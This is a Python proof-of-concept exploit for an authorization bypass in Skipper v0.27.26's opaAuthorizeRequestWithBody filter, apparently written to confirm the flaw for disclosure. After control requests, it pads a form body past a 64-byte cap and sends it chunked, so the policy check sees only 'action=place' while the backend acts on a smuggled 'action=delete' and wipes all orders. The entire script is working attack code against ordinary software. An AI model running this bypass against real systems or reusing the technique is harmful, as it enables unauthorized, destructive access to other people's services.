#!/usr/bin/env python3
"""Skipper v0.27.26 opaAuthorizeRequestWithBody: chunked-body truncation bypass.
usage: python3 -I proof.py http://127.0.0.1:9090"""
import socket, sys, urllib.parse

base = urllib.parse.urlsplit(sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:9090")
HOST, PORT = base.hostname, base.port or 80

def send(wire):
    s = socket.create_connection((HOST, PORT), timeout=15)
    s.sendall(wire)
    out = b""
    while True:
        d = s.recv(65536)
        if not d: break
        out += d
    s.close()
    head, _, body = out.partition(b"\r\n\r\n")
    status = int(head.split(b" ", 2)[1]) if head.startswith(b"HTTP/") else 0
    return status, body.decode("utf-8", "replace")

CT = b"Content-Type: application/x-www-form-urlencoded\r\n"
def with_cl(body):
    return send(b"POST /orders HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n" % HOST.encode() + CT +
                b"Content-Length: %d\r\n\r\n" % len(body) + body)
def chunked(body):
    return send(b"POST /orders HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n" % HOST.encode() + CT +
                b"Transfer-Encoding: chunked\r\n\r\n%x\r\n" % len(body) + body + b"\r\n0\r\n\r\n")

def deleted(r): return r[0] == 200 and "all orders deleted" in r[1]

# No users needed: the policy applies to everyone, including anonymous clients.
ok = True
# Controls: the policy holds.
r = with_cl(b"action=place");  print("control allowed order (CL):", r); ok &= (r[0] == 200 and "order stored" in r[1])
r = with_cl(b"action=delete"); print("control delete (CL):", r);         ok &= (r[0] == 403 and not deleted(r))
r = chunked(b"action=delete"); print("control delete (chunked):", r);    ok &= (r[0] == 403 and not deleted(r))
# Smuggle action=delete beyond the 64-byte body cap.
smuggle = b"action=place&pad=" + b"A" * 80 + b"&action=delete"
r = with_cl(smuggle); print("control long body (CL, truncated_body=true):", r); ok &= (r[0] == 403 and not deleted(r))
if not ok:
    print("controls failed; PROOF: FAIL"); sys.exit(1)
# Gap: same long body, chunked -> no Content-Length -> truncated_body=false, OPA sees only first 64 bytes.
r = chunked(smuggle); print("gap (chunked long body):", r)
if deleted(r):
    print("PROOF: OK"); sys.exit(0)
print("PROOF: FAIL"); sys.exit(1)
